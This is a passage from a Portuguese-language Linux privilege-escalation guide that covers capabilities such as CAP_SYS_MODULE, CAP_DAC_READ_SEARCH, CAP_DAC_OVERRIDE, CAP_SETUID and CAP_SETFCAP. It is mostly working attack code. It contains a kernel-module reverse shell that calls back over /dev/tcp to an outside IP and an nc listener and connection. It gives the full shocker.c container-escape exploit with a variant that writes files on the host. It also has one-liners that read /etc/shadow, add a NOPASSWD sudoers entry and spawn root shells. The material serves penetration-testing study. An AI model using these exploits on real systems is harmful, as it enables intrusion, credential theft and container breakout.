
1. Obtenha a **arquitetura** `uname -m`
2. Encontre um **shellcode** para a arquitetura ([https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128))
3. Encontre um **programa** para **injetar** o **shellcode** na memória de um processo ([https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c))
4. **Modifique** o **shellcode** dentro do programa e **compile-o** `gcc inject.c -o inject`
5. **Injete-o** e obtenha seu **shell**: `./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

**[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** permite que um processo **carregue e descarregue módulos do kernel (`init_module(2)`, `finit_module(2)` e chamadas de sistema `delete_module(2)`)**, oferecendo acesso direto às operações centrais do kernel. Esse recurso apresenta riscos críticos de segurança, pois o carregamento de um módulo pode modificar o comportamento do kernel e talvez romper os limites de isolamento.<sup>[[6]](#references)[[14]](#references)</sup>
Em um contêiner Linux comum executado como root, isso afeta o **kernel compartilhado do host** e, portanto, permite escapar diretamente do contêiner. O recurso precisa estar efetivo no namespace de usuário inicial, pois o carregamento de módulos não é isolado por namespaces. Um ambiente de execução com kernel em espaço de usuário ou isolado por VM, como gVisor, Kata ou Hyper-V, altera qual limite do kernel pode ser alcançado. O carregamento de módulos ainda pode ser bloqueado por `modules_disabled`, pelo bloqueio do kernel, pela exigência de assinaturas, pelo seccomp ou por um LSM.<sup>[[14]](#references)</sup>

**Exemplo com binário**

No exemplo a seguir, o binário **`python`** tem esse recurso.

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

Por padrão, o comando **`modprobe`** verifica se há arquivos de lista de dependências e de mapeamento no diretório **`/lib/modules/$(uname -r)`**.\
Para explorar isso, vamos criar uma pasta falsa **lib/modules** :

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

Em seguida, **compile o módulo do kernel (você encontra dois exemplos abaixo) e copie-o** para essa pasta:

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

Por fim, execute o código Python necessário para carregar esse módulo do kernel:

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**Exemplo 2 com binário**

No exemplo a seguir, o binário **`kmod`** tem esse recurso.

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

Isso significa que é possível usar o comando **`insmod`** para inserir um módulo do kernel. Siga o exemplo abaixo para obter um **shell reverso** explorando esse privilégio.

**Exemplo com ambiente (escape do Docker)**

Você pode verificar os recursos habilitados dentro do contêiner do Docker usando:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Na saída anterior, você pode ver que o recurso **SYS_MODULE** está habilitado.<sup>[[14]](#references)</sup>

**Crie** o **módulo do kernel** que executará um shell reverso e o **Makefile** para **compilá-lo** :

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> O espaço em branco antes de cada palavra make no Makefile **deve ser uma tabulação, não espaços**!

Execute `make` para compilá-lo.

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

Por fim, inicie `nc` em um shell e **carregue o módulo** em outro; assim, você capturará o shell no processo do nc:

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**O código desta técnica foi copiado do laboratório "Abusing SYS_MODULE Capability" de** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

Outro exemplo desta técnica pode ser encontrado em [https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host)

## CAP_DAC_READ_SEARCH

[**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html) permite que um processo **contorne as permissões de leitura de arquivos e de leitura e execução de diretórios**. Também autoriza `open_by_handle_at(2)`, que interpreta um identificador de arquivo válido em relação a um descritor de arquivo de montagem do mesmo sistema de arquivos montado. Isso não expõe automaticamente todos os arquivos fora do namespace de montagem do processo. Para escapar usando identificadores de arquivo, também é necessário ter uma referência a um sistema de arquivos relevante no host, identificadores válidos ou que possam ser descobertos, um sistema de arquivos e uma disposição de armazenamento compatíveis, e nenhuma restrição do runtime ou do LSM. A técnica histórica "Shocker" do Docker demonstrou essa combinação em configurações vulneráveis, conforme analisado [aqui](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3).<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**Isso significa que você pode contornar as verificações de permissão de leitura de arquivos e de leitura e execução de diretórios**.<sup>[[14]](#references)</sup>

Para um **executável personalizado** com esse recurso, examine o que ele lê e retorna ao processo que o chamou. Um auxiliar de varredura de arquivos que aceita um caminho protegido escolhido pelo chamador e um tamanho de prefixo também escolhido pelo chamador, e então revela um resumo completo desse prefixo, pode funcionar como um oráculo de leitura de arquivos: depois de recuperar os primeiros `n-1` bytes, compare os resumos candidatos para cada possível byte seguinte com o resumo do auxiliar para o comprimento `n`. Isso não depende de encontrar uma colisão criptográfica nem especificamente do MD5; depende de consultas repetidas com comprimentos escolhidos e de resumos visíveis e determinísticos. Um resumo do arquivo inteiro, sem controle do prefixo, não permite seguir o mesmo caminho. Confirme que o chamador pode executar o auxiliar, que o recurso do arquivo se torna efetivo, que o caminho escolhido é acessível no namespace de montagem do auxiliar e que o comportamento de entrada e saída realmente existe. Não execute um auxiliar privilegiado desconhecido apenas para testá-lo durante uma enumeração passiva.

**Exemplo com binário**

O binário pode ler arquivos acessíveis em seus namespaces. Portanto, se um arquivo como `tar` tiver essa capacidade, ele poderá ler o arquivo shadow:

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**Exemplo com o binário 2**

Neste caso, suponhamos que o binário **`python`** tenha essa capacidade. Para listar os arquivos do diretório raiz, você poderia fazer:

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

E, para ler um arquivo, você poderia fazer:

```python
print(open("/etc/shadow", "r").read())
```

**Exemplo em ambiente (escape do Docker)**

Você pode verificar as capacidades habilitadas dentro do contêiner Docker usando `capsh --print`.<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Na saída anterior, você pode ver que a capacidade **DAC_READ_SEARCH** está habilitada. Ela contorna as verificações de leitura e pesquisa do DAC e permite `open_by_handle_at(2)`; por si só, não é uma capacidade de depuração de processos.<sup>[[14]](#references)</sup>

Você pode descobrir como o exploit a seguir funciona em [https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3), mas, resumidamente, **CAP_DAC_READ_SEARCH** permite percorrer o sistema de arquivos sem verificações de permissões e usar `open_by_handle_at(2)`; isso pode expor arquivos abertos por outros processos quando os namespaces e pontos de montagem relevantes estão acessíveis.<sup>[[13]](#references)[[14]](#references)</sup>

O exploit original que abusa dessas permissões para ler arquivos do host pode ser encontrado aqui: [http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c); a seguir está uma **versão modificada que permite passar o arquivo a ser lido como primeiro argumento e despejar o resultado em um arquivo**.<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> O exploit precisa encontrar um ponteiro para algo montado no host. O exploit original usava o arquivo /.dockerinit, e esta versão modificada usa /etc/hostname. Se o exploit não funcionar, talvez seja necessário definir um arquivo diferente. Para encontrar um arquivo montado no host, basta executar o comando mount:

![CAP SYS MODULE - CAP DAC READ SEARCH: O exploit precisa encontrar um ponteiro para algo montado no host. O exploit original usava o arquivo /.dockerinit, e esta versão modificada usa...](<../../images/image (407) (1).png>)

**O código desta técnica foi copiado do laboratório «Abusing DAC_READ_SEARCH Capability» de** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**Esta capacidade contorna as verificações de permissão de leitura e gravação de arquivos e a maioria das verificações de execução**; ainda é necessário definir pelo menos um bit de execução para executar um arquivo comum. Ela não sobrepõe uma montagem somente leitura, um estado imutável nem uma negação do LSM.<sup>[[14]](#references)</sup>

Procure arquivos que se tornem legíveis ou graváveis por meio da associação a um grupo privilegiado; os alvos úteis dependem do proprietário e dos bits de modo do alvo.<sup>[[14]](#references)</sup>

**Exemplo com um binário**

Neste exemplo, o vim tem essa capacidade, então você pode modificar qualquer arquivo, como _passwd_, _sudoers_ ou _shadow_:

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**Exemplo com o binário 2**

Neste exemplo, o binário **`python`** terá essa capacidade. Você pode usar o Python para sobrescrever qualquer arquivo:

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**Exemplo com ambiente + CAP_DAC_READ_SEARCH (escape do Docker)**

`CAP_DAC_READ_SEARCH` permite `open_by_handle_at(2)`, mas **não** contorna as verificações de permissão de gravação. A gravação por meio de um identificador resolvido também exige acesso de gravação para o UID/GID efetivo do sistema de arquivos do processo ou pela ACL, ou então `CAP_DAC_OVERRIDE`. A referência ao sistema de arquivos pertinente no host, os identificadores de arquivo compatíveis, uma montagem gravável e a política do ambiente de execução/LSM também precisam permitir a operação. Verifique as capacidades efetivas e a identidade; nenhuma capacidade, por si só, comprova que um alvo no host pode ser gravado. Consulte [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) e [open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html).<sup>[[14]](#references)[[26]](#references)</sup>

Antes de tudo, leia a seção anterior sobre [**abuso da capacidade DAC_READ_SEARCH para ler arquivos arbitrários**](linux-capabilities.md#cap_dac_read_search) do host e **compile** o exploit.\
O exemplo histórico a seguir tenta abrir um arquivo localizado com `O_RDWR`; isso só funciona quando as condições anteriores do sistema de arquivos e de permissão de escrita são satisfeitas:

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

Para escapar do contêiner Docker, você poderia **baixar** do host os arquivos `/etc/shadow` e `/etc/passwd`, **adicionar** a eles um **novo usuário**, e usar **`shocker_write`** para sobrescrevê-los. Depois, **acessar** via **ssh**.

**O código dessa técnica foi copiado do laboratório “Abusing DAC_OVERRIDE Capability” de** [**https://www.pentesteracademy.com**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

## CAP_CHOWN

**Essa capacidade permite que um processo altere a propriedade de arquivos**.<sup>[[14]](#references)</sup>

**Exemplo com binário**

Suponha que o binário **`python`** tenha essa capacidade; você pode alterar o proprietário de um arquivo como **`shadow`** e, em seguida, usar o acesso obtido para modificá-lo, se as outras permissões permitirem:

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

Ou com o binário **`ruby`** tendo essa capacidade:

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**Essa capacidade contorna as verificações de propriedade em muitas operações de arquivos, inclusive na alteração de permissões**.<sup>[[14]](#references)</sup>

**Exemplo com binário**

Se o Python tiver essa capacidade, você poderá alterar as permissões do arquivo shadow, **alterar a senha do root** e elevar privilégios:

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**Essa capacidade permite que um processo altere seu ID de usuário efetivo, sujeito às regras de credenciais e capacidades impostas pelo kernel**.<sup>[[14]](#references)</sup>

**Exemplo com binário**

Se o Python tiver essa **capacidade**, você poderá abusar dela facilmente para elevar privilégios a root:

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**Outra maneira:**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

Para um executável **personalizado** com `CAP_SETUID` efetiva, inspecione o caminho de execução alcançável em vez de presumir que a capacidade, por si só, concede um shell. Texto controlado pelo chamador passado como *string de formato* para [`printf`](https://man7.org/linux/man-pages/man3/printf.3.html) pode expor ou alterar a memória do processo; uma transição de privilégios útil ainda depende de uma chamada vulnerável, de uma entrada controlável e de uma ação posterior a `setuid(0)`. Se essa ação iniciar um auxiliar externo pelo nome, verifique a identidade efetiva no momento da inicialização, o `PATH` real e se algum diretório pesquisado anteriormente pode ser gravado e percorrido pelo chamador. Uma capacidade de arquivo ineficaz, `no_new_privs`, um caminho fixo e confiável para o auxiliar ou um ramo inacessível altera o resultado. Analise o binário ou o código-fonte disponível offline; não execute um auxiliar privilegiado suspeito durante a enumeração de rotina.

## CAP_SETGID

**Essa capacidade permite que um processo altere seu ID de grupo efetivo, sujeito às regras de credenciais e capacidades impostas pelo kernel**.<sup>[[14]](#references)</sup>

Há muitos arquivos que você pode **sobrescrever para escalar privilégios** ; [**você pode encontrar ideias aqui**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges).

**Exemplo com binário**

Neste caso, procure arquivos interessantes que um grupo possa ler, pois você pode se passar por qualquer grupo:

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

Depois de encontrar um arquivo que possa explorar (por meio de leitura ou escrita) para escalar privilégios, você pode **obter um shell se passando pelo grupo interessante** com:

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

Neste caso, o grupo shadow foi impersonado, então você pode ler o arquivo `/etc/shadow`:

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>Cadeia combinada: CAP_SETGID + CAP_CHOWN

Quando ambas as capacidades estão disponíveis no mesmo auxiliar, uma cadeia prática é:

1. Alterar o EGID para `shadow` (ou outro grupo privilegiado).
2. Usar `chown` em `/etc/shadow` para definir seu UID, mantendo o grupo `shadow`.
3. Ler um hash de destino e quebrá-lo ou usá-lo para avançar.

```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

Isso evita a necessidade de obter acesso root diretamente e costuma ser suficiente para avançar por meio da reutilização de credenciais.

Se o **docker** estiver instalado, você poderá **se passar pelo** **grupo docker** e explorá-lo para se comunicar com o [**socket do docker** e escalar privilégios](#writable-docker-socket).

## CAP_SETFCAP

**Essa capacidade permite que um processo defina capacidades de arquivo**.<sup>[[14]](#references)</sup>

**Exemplo com binário**

Se o Python tiver essa **capacidade**, você poderá explorá-la com muita facilidade para escalar privilégios até root:

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> Um conjunto de capacidades de arquivo recém-escrito substitui o conjunto anterior; se o auxiliar for executado em seguida apenas com as novas capacidades, ele poderá deixar de manter `CAP_SETFCAP` para atualizar outro arquivo.<sup>[[14]](#references)[[25]](#references)</sup>

Depois de obter a [capacidade SETUID](linux-capabilities.md#cap_setuid), você pode consultar a seção correspondente para ver como escalar privilégios.

**Exemplo com ambiente (escape do Docker)**

O conjunto padrão de capacidades documentado pelo Docker inclui **CAP_SETFCAP**, mas o conjunto real depende da configuração do ambiente de execução.<sup>[[19]](#references)</sup>
Você pode inspecionar as capacidades do processo com:

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

Essa capacidade permite gravar capacidades de arquivo, mas, por si só, não concede essas capacidades ao processo atual nem contorna as regras de arquivo, conjunto limitador e namespace aplicadas quando o arquivo é executado.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

As capacidades permitidas do arquivo são limitadas pelo conjunto limitador de capacidades do processo, e o bit efetivo do arquivo controla se o conjunto permitido do arquivo é elevado ao conjunto efetivo do processo. Por isso, adicionar capacidades a um arquivo não torna automaticamente utilizável, no momento da execução, cada capacidade solicitada.<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

[**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html) oferece várias operações sensíveis, incluindo acesso a `/dev/mem`, `/dev/kmem` ou `/proc/kcore`, alteração de `mmap_min_addr`, acesso às chamadas de sistema `ioperm(2)` e `iopl(2)`, além de vários comandos de disco. O `FIBMAP ioctl(2)` também é habilitado por meio dessa capacidade, o que já causou problemas no [passado](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html). De acordo com a página de manual, isso também permite que seu titular execute diversas operações específicas de dispositivos em outros dispositivos.<sup>[[14]](#references)</sup>

Isso pode ser útil para **elevação de privilégios** e **escape do Docker**.<sup>[[14]](#references)</sup>

A capacidade, por si só, não expõe uma interface útil. Para escapar do contêiner, também é necessário ter acesso a um dispositivo ou recurso do host, permissões de cgroup de dispositivos e do sistema de arquivos, além de uma técnica específica para o hardware e o kernel. Restrições rigorosas a `/dev/mem`, o bloqueio do kernel, a virtualização, o seccomp e as políticas de LSM geralmente eliminam os caminhos genéricos. Primeiro, valide a capacidade e a exposição:

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

Se `/dev/mem` for a interface aprovada, um laboratório descartável pode demonstrar a exposição de memória de nós entre fronteiras, lendo e calculando o hash de um intervalo selecionado com base no mapa de hardware desse laboratório:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

Não adivinhe o intervalo: a leitura de algumas regiões MMIO pode ter efeitos colaterais, e um endereço válido em uma plataforma pode controlar hardware ou memória do kernel em outra. A modificação da memória do kernel ou o controle de dispositivos requer uma prova aprovada e específica para a plataforma; não existe um exemplo universal seguro de gravação bruta.

## CAP_KILL

**Esta capacidade contorna as verificações de permissão para enviar sinais a processos nos casos definidos pelo kernel**.<sup>[[14]](#references)</sup>

**Exemplo com binário**

